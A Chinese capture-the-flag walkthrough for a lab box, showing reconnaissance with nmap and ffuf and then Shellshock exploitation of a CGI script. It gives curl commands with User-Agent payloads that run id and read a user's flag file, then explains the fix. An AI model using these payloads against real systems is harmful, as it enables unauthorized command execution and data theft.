# Uptime Monitor 题解

本题从初始靶机开始，目标是通过公开 Web 服务找到 CGI 脚本，验证 Shellshock，并取得普通用户权限范围内的 Flag。

## 端口与 Web 侦察

启动靶机后，在攻击沙箱中设置当前实例分配的私网地址：

~~~bash
$ read -r -p 'Target IP: ' TARGET_IP
$ nmap -sC -sV -p- "$TARGET_IP"
~~~

扫描结果中的关键端口摘录：

~~~text
PORT      STATE SERVICE
80/tcp    open  http
2222/tcp  open  ssh
~~~

当前靶机开放 HTTP TCP 80 和 SSH TCP 2222。SSH 禁用密码与键盘交互认证，本题不依赖 SSH 登录。

~~~bash
$ curl -i "http://$TARGET_IP/"
~~~

首页返回 HTTP 200，页面只有简短提示：

~~~text
Don't Bug Me!
~~~

页面没有链接到维护脚本。继续枚举目录和 CGI 脚本：

~~~bash
$ ffuf -w /usr/share/wordlists/dirb/common.txt:FUZZ -u "http://$TARGET_IP/FUZZ/" -ic
~~~

目录枚举中应注意 cgi-bin 这一结果。目录响应可能为 403；当前健康检查允许目录请求返回 403 或 404，因此不要把目录列表失败当作脚本不存在。

重点观察 cgi-bin。当前目录不允许列出文件，可能返回 403；这只说明目录列表被禁止，不代表目录内的脚本无法访问。

~~~bash
$ ffuf -w /usr/share/wordlists/dirb/small.txt:FUZZ -u "http://$TARGET_IP/cgi-bin/FUZZ.sh" -ic
~~~

命中项为：

~~~text
user    [Status: 200]
~~~

当前目标中能发现 user.sh。用普通 GET 请求确认它确实是动态 CGI，而不是静态页面：

~~~bash
$ curl -i "http://$TARGET_IP/cgi-bin/user.sh"
~~~

响应中的固定内容为：

~~~text
HTTP/1.1 200 OK
Content-Type: text/plain

Just an uptime test script
~~~

正文后面还有 uptime 输出；运行时间和负载会随实例变化，不应把某次动态数值当作固定答案。

## Shellshock：通过 HTTP Header 执行命令

Apache 的原生 mod_cgi 会将 HTTP 请求头转换为 CGI 环境变量。User-Agent 对应 HTTP_USER_AGENT。当前脚本由未修补的 GNU Bash 4.3 执行；CVE-2014-6271 的问题是 Bash 导入环境中的函数定义时，错误地继续解析定义之后的内容。

因此，利用请求不需要先登录 SSH，也不需要建立反向 Shell。攻击端只需将函数形状的环境值放进 User-Agent，后面的命令就会在 CGI 进程的身份下执行。下面的 printf 先输出 CGI 响应头分隔符，避免命令结果被 Apache 当作无效响应头。

~~~bash
$ curl -i \
  -H "User-Agent: () { :;}; printf 'Content-Type: text/plain\\r\\n\\r\\n'; /usr/bin/id" \
  "http://$TARGET_IP/cgi-bin/user.sh"
~~~

响应正文应包含目标系统身份：

~~~text
uid=1001(shelly)
~~~

这条 id 输出来自目标 HTTP 响应。它证明命令由 CGI 进程以 shelly 身份执行；它不是攻击沙箱本机的 id，也不表示已经获得交互式 Shell。

## 读取 User Flag

已确认 CGI 命令以 shelly 身份执行。直接通过同一条 HTTP 利用路径读取普通用户的 Flag 文件：

~~~bash
$ curl -sS \
  -H "User-Agent: () { :;}; printf 'Content-Type: text/plain\\r\\n\\r\\n'; /bin/cat /home/shelly/user.txt" \
  "http://$TARGET_IP/cgi-bin/user.sh"
~~~

响应正文返回当前实例的完整 User Flag：

~~~text
TTP{...}
~~~

TTP{...} 只是格式占位符；提交本次实例实际返回的值。本题到此结束。

## 漏洞原因与修复

漏洞入口不是 uptime 命令本身，而是 Apache CGI 向未修补 Bash 传递请求环境变量时，Bash 错误解析函数定义之后的内容。修复时应升级到已修复的 Bash 版本，移除不必要的 CGI 接口，并确保 Web 服务进程只拥有完成业务所需的最小权限。

## 参考资料

- dua2z3rr，Shocker Walkthrough - Shellshock Vulnerability & Perl Sudo Exploitation（2025-10-22 发布，2026-09-01 更新）：https://dua2z3rr.github.io/posts/Shocker-Walkthrough/
- Strikoder，Shocker writeup & walkthrough：https://strikoder.com/writeups/shocker
- RFC 3875 §4.1.18：https://datatracker.ietf.org/doc/html/rfc3875#section-4.1.18
- CVE-2014-6271：https://access.redhat.com/security/cve/cve-2014-6271
- sudoers(5)：https://man7.org/linux/man-pages/man5/sudoers.5.html
